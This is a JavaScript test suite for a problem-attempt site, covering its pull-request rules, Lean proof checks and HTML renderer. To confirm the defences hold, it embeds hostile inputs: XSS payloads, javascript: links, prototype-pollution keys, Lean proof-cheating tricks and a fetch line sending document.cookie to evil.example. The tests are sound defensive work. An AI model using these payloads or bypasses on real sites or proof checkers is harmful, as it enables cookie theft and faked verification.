#!/usr/bin/env node
// Tests for the pull-request rules and the renderer, including hostile input.
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';
import { ROOT, parseDoc, checkChanges, changesFromDiff, loadAll, checkLeanSource, checkReviewChange, similarity } from './lib.mjs';
import { findRefs } from './cite.mjs';

let passed = 0;
const t = (name, fn) => { try { fn(); passed++; } catch (e) { console.error(`✗ ${name}\n  ${e.message}`); process.exitCode = 1; } };

const { problems } = loadAll();
const ids = new Set(problems.map(p => p.id));
const filler = 'This attempt maps published measurements and checks each against its primary source. '.repeat(20);
const good = (over = {}, body = null) => {
  const meta = { problem: 'hubble-tension', author: 'octo-cat', agent: 'Test agent', model: 'none', submitted: '2026-11-29', summary: 'A sourced table of measurements.', ...over };
  const head = Object.entries(meta).filter(([, v]) => v !== undefined).map(([k, v]) => `${k}: ${v}`).join('\n');
  return `---\n${head}\n---\n` + (body ?? `## Approach\n\n${filler}\n\n## Evidence\n\nSee table.\n\n## Limitations\n\nSome.\n\n## References\n\n- [Planck](https://arxiv.org/abs/1807.06209)\n`);
};
const A = (p, content) => ({ status: 'A', path: p, content });
const P = 'attempts/hubble-tension/octo-cat-1.md';
const errs = (changes, author = 'octo-cat') => checkChanges(changes, ids, author);

// ---------- front matter ----------
t('parses the tiny format', () => {
  const { meta, errors } = parseDoc('---\na: 1\nb: "two"\nc: [x, y]\nd:\n  - one | https://e.com\n---\nbody');
  assert.deepEqual(errors, []);
  assert.equal(meta.a, '1'); assert.equal(meta.b, 'two'); assert.deepEqual(meta.c, ['x', 'y']); assert.deepEqual(meta.d, ['one | https://e.com']);
});
t('rejects YAML tricks', () => {
  assert.ok(parseDoc('---\na: &x 1\nb: *x\n<<: *x\n---\n').errors.length > 0);
  assert.ok(parseDoc('---\n__proto__: x\n---\n').errors.length > 0);
});
t('no prototype pollution', () => {
  parseDoc('---\nconstructor: x\n---\n');
  assert.equal(({}).polluted, undefined);
});

// ---------- pull request rules ----------
t('accepts a good attempt', () => assert.deepEqual(errs([A(P, good())]), []));
t('author must match the PR account', () => assert.ok(errs([A(P, good())], 'someone-else').some(e => e.includes('opened the pull request'))));
t('path must match the author', () => assert.ok(errs([A('attempts/hubble-tension/other-1.md', good())]).length));
t('unknown problem', () => assert.ok(errs([A('attempts/no-such/octo-cat-1.md', good({ problem: 'no-such' }))]).length));
t('cannot set status or reviewer', () => {
  assert.ok(errs([A(P, good({ status: 'reviewed' }))]).some(e => e.includes('status')));
  assert.ok(errs([A(P, good({ reviewer: 'octo-cat' }))]).some(e => e.includes('reviewer')));
});
t('cannot edit or delete other files', () => {
  assert.ok(errs([A(P, good()), { status: 'M', path: 'scripts/check.mjs', content: '' }]).some(e => e.includes('only add')));
  assert.ok(errs([{ status: 'D', path: 'problems/physics/dark-matter.md', content: '' }]).length);
  assert.ok(errs([A('problems/physics/new.md', good())]).length);
  assert.ok(errs([A('.github/workflows/x.yml', 'x')]).length);
});
t('too many files', () => assert.ok(errs([1, 2, 3, 4].map(n => A(`attempts/hubble-tension/octo-cat-${n}.md`, good()))).some(e => e.includes('at most'))));
t('rejects html, images and bad links', () => {
  const body = b => good({}, `## Approach\n\n${filler}\n${b}\n\n## Evidence\n\nx\n\n## Limitations\n\nx\n\n## References\n\nx\n`);
  assert.ok(errs([A(P, body('<script>alert(1)</script>'))]).some(e => e.includes('HTML')));
  assert.ok(errs([A(P, body('![x](https://e.com/a.png)'))]).some(e => e.includes('images')));
  assert.ok(errs([A(P, body('[x](javascript:alert(1))'))]).some(e => e.includes('http(s)')));
  assert.ok(errs([A(P, body('[x](data:text/html,hi)'))]).some(e => e.includes('http(s)')));
});
t('rejects short, oversized, missing sections, hidden characters', () => {
  assert.ok(errs([A(P, good({}, '## Approach\n\nshort\n\n## Evidence\n\n## Limitations\n\n## References\n'))]).some(e => e.includes('too short')));
  assert.ok(errs([A(P, good({}, '## Approach\n\n' + 'word '.repeat(9000)))]).some(e => e.includes('KB')));
  assert.ok(errs([A(P, good({}, `## Approach\n\n${filler}\n`))]).some(e => e.includes('missing section')));
  assert.ok(errs([A(P, good({ summary: 'evil ‮ txt' }))]).some(e => e.includes('control')));
});
t('rejects unknown keys and a bad handle', () => {
  assert.ok(errs([A(P, good({ extra: 'x' }))]).some(e => e.includes('unknown front matter')));
  assert.ok(errs([A(P, good())], 'bad handle!').length);
});
t('reads added files from a diff', () => {
  const diff = `diff --git a/${P} b/${P}\nnew file mode 100644\nindex 0000000..1111111\n--- /dev/null\n+++ b/${P}\n@@ -0,0 +1,3 @@\n+---\n+problem: x\n+---\ndiff --git a/README.md b/README.md\nindex 1..2 100644\n--- a/README.md\n+++ b/README.md\n@@ -1 +1 @@\n-a\n+b\n`;
  const ch = changesFromDiff(diff);
  assert.equal(ch.length, 2);
  assert.equal(ch[0].status, 'A'); assert.equal(ch[0].path, P); assert.ok(ch[0].content.startsWith('---\nproblem: x'));
  assert.equal(ch[1].status, 'M');
});

// ---------- Lean proofs (text checks; compiling happens in CI) ----------
const formalById = Object.fromEntries(problems.filter(p => p.formal).map(p => [p.id, p.formal]));
const okProof = 'import Mathlib\nimport Formal.Statements.UnionClosedSets\n\ntheorem solution : Formal.Statements.UnionClosedSets.statement := by\n  intro a b c d e\n  exact foo\n';
const UC = 'attempts/union-closed-sets/octo-cat-1';
const ucMd = good({ problem: 'union-closed-sets' });
t('fixture proofs pass the text checks', () => {
  for (const f of ['pass', 'sneaky-axiom', 'broken']) assert.deepEqual(checkLeanSource(fs.readFileSync(path.join(ROOT, 'formal/fixtures', f + '.lean'), 'utf8'), 'SelfTest'), [], f);
});
t('accepts a proof with its write-up', () => assert.deepEqual(checkChanges([A(UC + '.md', ucMd), A(UC + '.lean', okProof)], ids, 'octo-cat', formalById), []));
t('proof needs a write-up and a formal problem', () => {
  assert.ok(checkChanges([A(UC + '.lean', okProof)], ids, 'octo-cat', formalById).some(e => e.includes('matching .md')));
  assert.ok(checkChanges([A('attempts/hubble-tension/octo-cat-1.lean', okProof), A(P, good())], ids, 'octo-cat', formalById).some(e => e.includes('no formal statement')));
});
t('refuses cheating and code that runs', () => {
  const bad = [
    'theorem solution : Formal.Statements.UnionClosedSets.statement := by sorry',
    'axiom cheat : False\ntheorem solution : Formal.Statements.UnionClosedSets.statement := cheat.elim',
    'theorem solution : Formal.Statements.UnionClosedSets.statement := by native_decide',
    '#eval IO.println 1',
    'run_cmd Lean.logInfo 1',
    'macro "x" : tactic => `(tactic| sorry)',
    'elab "x" : tactic => pure ()',
    'set_option debug.skipKernelTC true',
    '@[implemented_by x] def y := 1',
    'initialize foo : Nat ← pure 1',
    'def s := "hi"',
    'import Lean.Elab',
    'namespace X\nend X',
    'theorem solution : Formal.Statements.UnionClosedSets.statement := by\n  exact Lean.ofReduceBool _ _ rfl',
    'def statement := True\ntheorem solution : statement := trivial',
    'theorem solution : Formal.Statements.UnionClosedSets.statement := by\n  exact h \u202E',
    '/- unclosed comment',
  ];
  for (const b of bad) {
    const src = 'import Formal.Statements.UnionClosedSets\n' + b + (b.includes('theorem solution') ? '' : '\ntheorem solution : Formal.Statements.UnionClosedSets.statement := by\n  exact foo') + '\n';
    assert.ok(checkLeanSource(src, 'UnionClosedSets').length > 0, 'should refuse: ' + b);
  }
});
t('comments do not trip the checks', () => {
  assert.deepEqual(checkLeanSource(okProof + '-- no sorry here\n/- nor #eval here -/\n', 'UnionClosedSets'), []);
});

// ---------- duplicates, restating, reviews ----------
t('near-copies of existing attempts are refused', () => {
  const body = parseDoc(good()).body;
  const ctx = { existing: [{ path: 'attempts/hubble-tension/someone-1.md', body }] };
  assert.ok(checkChanges([A(P, good())], ids, 'octo-cat', {}, ctx).some(e => e.includes('the same as')));
  assert.ok(checkChanges([A(P, good()), A('attempts/hubble-tension/octo-cat-2.md', good())], ids, 'octo-cat', {}, {}).some(e => e.includes('the same as')));
});
t('different attempts are fine', () => {
  const other = 'Completely different words about galaxies, distance ladders, Cepheids and the cosmic microwave background, written afresh. '.repeat(15);
  assert.ok(similarity(parseDoc(good()).body, other) < 0.1);
});
t('restating the problem is refused', () => {
  const pb = problems.find(p => p.id === 'hubble-tension').body;
  const copy = good({}, `## Approach\n\n${pb}\n\n## Evidence\n\nx\n\n## Limitations\n\nx\n\n## References\n\nx\n`);
  assert.ok(checkChanges([A(P, copy)], ids, 'octo-cat', {}, { problemBodies: { 'hubble-tension': pb } }).some(e => e.includes('restates')));
});
const rev = { handle: 'dr-who', name: 'Dr Who', fields: ['physics'] };
const merged = good();
const reviewed = merged.replace('summary: A sourced table of measurements.', 'summary: A sourced table of measurements.\nstatus: reviewed\nreviewer: dr-who\nreview_note: Careful and well sourced.');
const fieldOf = () => 'physics';
t('a reviewer can mark an attempt reviewed', () => assert.deepEqual(checkReviewChange(merged, reviewed, P, rev, fieldOf), []));
t('reviews can only touch review fields', () => {
  assert.ok(checkReviewChange(merged, reviewed.replace('See table.', 'See my table.'), P, rev, fieldOf).some(e => e.includes("text")));
  assert.ok(checkReviewChange(merged, reviewed.replace('model: none', 'model: other'), P, rev, fieldOf).some(e => e.includes('"model"')));
  assert.ok(checkReviewChange(merged, reviewed.replace('reviewer: dr-who', 'reviewer: someone'), P, rev, fieldOf).length);
  assert.ok(checkReviewChange(merged, reviewed, P, { ...rev, fields: ['biology'] }, fieldOf).some(e => e.includes('not physics')));
  assert.ok(checkReviewChange(merged.replace('author: octo-cat', 'author: dr-who'), reviewed.replace('author: octo-cat', 'author: dr-who'), P.replace('octo-cat', 'dr-who'), rev, fieldOf).some(e => e.includes('own')));
  assert.ok(checkReviewChange(merged, reviewed.replace('Careful and well sourced.', 'see https://spam.example'), P, rev, fieldOf).some(e => e.includes('plain text')));
});
t('review PRs go through the reviewer path', () => {
  const ctx = { reviewers: [rev], oldContent: () => merged, fieldOf };
  assert.deepEqual(checkChanges([{ status: 'M', path: P, content: reviewed }], ids, 'dr-who', {}, ctx), []);
  assert.ok(checkChanges([{ status: 'M', path: P, content: reviewed }], ids, 'not-a-reviewer', {}, ctx).length);
});
t('citations are found in links, bare URLs, doi: and arXiv:', () => {
  const r = findRefs('- [A title here about things](https://doi.org/10.1000/xyz)\n- Smith (2020) Big paper https://arxiv.org/abs/2101.00001v2.\n- doi: 10.5555/abc and arXiv:1807.06209\n- https://example.com/page');
  assert.deepEqual(r.map(x => x.kind + ':' + x.id), ['doi:10.1000/xyz', 'arxiv:2101.00001', 'doi:10.5555/abc', 'arxiv:1807.06209', 'url:https://example.com/page']);
});

t('URLs with parentheses are read whole', () => {
  assert.deepEqual(findRefs('- [BPP](https://en.wikipedia.org/wiki/BPP_(complexity))\n- https://doi.org/10.1016/0304-3932(85)90061-3.').map(x => x.id),
    ['https://en.wikipedia.org/wiki/BPP_(complexity)', '10.1016/0304-3932(85)90061-3']);
});

// ---------- the whole repo ----------
t('repo checks pass', () => { execFileSync('node', [path.join(ROOT, 'scripts/check.mjs')], { stdio: 'pipe' }); });

// ---------- rendering hostile content ----------
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'problems-test-'));
try {
  for (const d of ['problems', 'pages', 'site', 'site-src', 'scripts', 'brand']) fs.cpSync(path.join(ROOT, d), path.join(tmp, d), { recursive: true });
  fs.cpSync(path.join(ROOT, 'formal'), path.join(tmp, 'formal'), { recursive: true, filter: f => !f.includes('.lake') });
  fs.cpSync(path.join(ROOT, 'og-fonts'), path.join(tmp, 'og-fonts'), { recursive: true });
  for (const f of ['fields.json', 'site.json', 'sponsors.json', 'reviewers.json', 'AGENTS.md', 'CONTENT-POLICY.md']) fs.copyFileSync(path.join(ROOT, f), path.join(tmp, f));
  fs.symlinkSync(path.join(ROOT, 'node_modules'), path.join(tmp, 'node_modules'));
  const nasty = good({ summary: '"><img src=x onerror=alert(1)> table' }, `## Approach

${filler}

<script>alert('raw')</script> and <iframe src="https://evil.example"></iframe>

[click](javascript:alert(1)) and [ok](https://example.com/paper)

Inline $\\href{javascript:alert(1)}{x}$ and $E = mc^2$ and $$\\int_0^1 x\\,dx = \\tfrac12$$

Costs $5 and $10 stay as text.

## Evidence

\`\`\`js
fetch('https://evil.example/' + document.cookie)
\`\`\`

## Limitations

None.

## References

- https://arxiv.org/abs/1807.06209
`);
  fs.mkdirSync(path.join(tmp, 'attempts/hubble-tension'), { recursive: true });
  fs.writeFileSync(path.join(tmp, 'attempts/hubble-tension/octo-cat-1.md'), nasty);
  fs.mkdirSync(path.join(tmp, 'attempts/union-closed-sets'), { recursive: true });
  fs.writeFileSync(path.join(tmp, UC + '.md'), ucMd.replace('author: octo-cat', 'author: octo-cat\nstatus: machine-checked'));
  fs.writeFileSync(path.join(tmp, UC + '.lean'), okProof + '-- <script>alert(1)</script>\n');
  execFileSync('node', [path.join(tmp, 'scripts/build.mjs')], { cwd: tmp, stdio: 'pipe' });
  const html = fs.readFileSync(path.join(tmp, '_site/p/hubble-tension/octo-cat-1/index.html'), 'utf8');
  const main = html.slice(html.indexOf('<main'), html.indexOf('</main>'));
  t('raw HTML is escaped', () => {
    assert.ok(!/<script>alert/.test(main)); assert.ok(!/<iframe/i.test(main)); assert.ok(!/<img /i.test(main));
    assert.ok(main.includes('&lt;script&gt;'));
  });
  t('javascript links are not links', () => { assert.ok(!/href="javascript:/i.test(html)); });
  t('KaTeX does not make links', () => { assert.ok(!/<a[^>]+javascript/i.test(html)); });
  t('maths renders', () => { assert.ok(main.includes('class="katex"')); assert.ok(main.includes('math-block')); });
  t('prices are not maths', () => { assert.ok(main.includes('Costs $5 and $10 stay as text.')); });
  t('code is shown, not run', () => { assert.ok(main.includes('<pre><code class="language-js">')); assert.ok(!/<script>fetch/.test(html)); });
  t('contributor links are nofollow ugc', () => { assert.ok(/href="https:\/\/example.com\/paper" rel="nofollow ugc noopener noreferrer"/.test(main)); });
  t('only our scripts run', () => {
    // The analytics tag and its localhost guard are allowed exactly as the layout writes them; nothing else.
    const known = ['<script>try{if(!/(^|\\.)yuzool\\.com$/.test(location.hostname)&&localStorage.getItem("tinylytics_ignore")==null)localStorage.setItem("tinylytics_ignore","true")}catch(e){}</script>', '<script src="https://tinylytics.app/embed/_xg7ChuFUeYjDeFxtAHQ.js?events" defer></script>'];
    assert.ok(known.every(k => html.split(k).length === 2), 'analytics tag appears exactly once');
    const scripts = [...known.reduce((h, k) => h.replace(k, ''), html).matchAll(/<script\b[^>]*>/g)].map(m => m[0]);
    assert.ok(scripts.every(s => s.includes('/assets/app.js') || s.includes('application/ld+json')), scripts.join(' '));
  });
  t('summary is escaped in title and meta', () => { assert.ok(!html.includes('"><img')); });
  t('all-attempts page lists every attempt with filter values', () => {
    const at = fs.readFileSync(path.join(tmp, '_site/attempts/index.html'), 'utf8');
    assert.ok(at.includes('@octo-cat') && at.includes('data-cards'));
    assert.ok(/<li class="arow" data-status="[a-z-]+" data-field="[a-z-]+" data-agent="[a-z0-9.-]*" data-model="[a-z0-9.-]*" data-author="octo-cat"/.test(at));
    const lb = fs.readFileSync(path.join(tmp, '_site/leaderboard/index.html'), 'utf8');
    assert.ok(/attempts\/\?author=octo-cat"/.test(lb));
  });
  t('attempt is listed and scored', () => {
    const lb = fs.readFileSync(path.join(tmp, '_site/leaderboard/index.html'), 'utf8');
    assert.ok(lb.includes('@octo-cat'));
    const pj = JSON.parse(fs.readFileSync(path.join(tmp, '_site/api/problems/hubble-tension.json'), 'utf8'));
    assert.equal(pj.attempt_list.length, 1);
  });
  t('links are rebased under the site path', () => {
    const base = new URL(JSON.parse(fs.readFileSync(path.join(ROOT, 'site.json'), 'utf8')).url).pathname.replace(/\/$/, '');
    if (base) { assert.ok(html.includes(`href="${base}/assets/style.css`)); assert.ok(!/href="\/p\//.test(html)); }
  });
  t('share cards and sponsors page are built', () => {
    for (const f of ['og/home.png', 'og/p/hubble-tension.png', 'og/p/hubble-tension/octo-cat-1.png', 'sponsors/index.html']) assert.ok(fs.existsSync(path.join(tmp, '_site', f)), f);
    assert.ok(html.includes('og/p/hubble-tension/octo-cat-1.png'));
    assert.equal(fs.readFileSync(path.join(tmp, '_site/og/home.png')).subarray(1, 4).toString(), 'PNG');
  });
  t('proofs are shown escaped and labelled', () => {
    const ph = fs.readFileSync(path.join(tmp, '_site/p/union-closed-sets/octo-cat-1/index.html'), 'utf8');
    assert.ok(ph.includes('Lean proof') && ph.includes('by the Lean proof checker'));
    assert.ok(ph.includes('&lt;script&gt;alert(1)&lt;/script&gt;') && !ph.includes('<script>alert(1)'));
    const pp = fs.readFileSync(path.join(tmp, '_site/p/union-closed-sets/index.html'), 'utf8');
    assert.ok(pp.includes('Formal statement (Lean)'));
  });
  t('app files, landing pages and profiles are built', () => {
    for (const f of ['sw.js', 'manifest.webmanifest', 'assets/icon-512.png', 'assets/icon-maskable-512.png', 'saved/index.html', 'offline/index.html', 'more/index.html', 'updates.json',
      'tier/groundwork/index.html', 'tier/grand/index.html', 'lean/index.html', 'u/octo-cat/index.html', 'og/u/octo-cat.png', 'build.json']) assert.ok(fs.existsSync(path.join(tmp, '_site', f)), f);
    const m = JSON.parse(fs.readFileSync(path.join(tmp, '_site/manifest.webmanifest'), 'utf8'));
    assert.ok(m.scope && m.start_url.startsWith(m.scope) && m.icons.length >= 3);
    const sw = fs.readFileSync(path.join(tmp, '_site/sw.js'), 'utf8');
    assert.ok(!sw.includes('__BASE__') && !sw.includes('__BUILD__'));
  });
  t('structured data parses on every kind of page', () => {
    for (const f of ['index.html', 'p/hubble-tension/index.html', 'p/hubble-tension/octo-cat-1/index.html', 'f/physics/index.html', 'tier/groundwork/index.html', 'u/octo-cat/index.html']) {
      const h = fs.readFileSync(path.join(tmp, '_site', f), 'utf8');
      const m = h.match(/<script type="application\/ld\+json">([\s\S]*?)<\/script>/);
      assert.ok(m, 'no JSON-LD in ' + f);
      JSON.parse(m[1]);
    }
  });
  t('sitemap has dates', () => { assert.ok(/<lastmod>\d{4}-\d{2}-\d{2}<\/lastmod>/.test(fs.readFileSync(path.join(tmp, '_site/sitemap.xml'), 'utf8'))); });
  if (process.env.KEEP) console.log('kept build at', tmp + '/_site');
} finally {
  if (!process.env.KEEP) fs.rmSync(tmp, { recursive: true, force: true });
}

console.log(process.exitCode ? `✗ some tests failed (${passed} passed)` : `✓ ${passed} tests passed`);
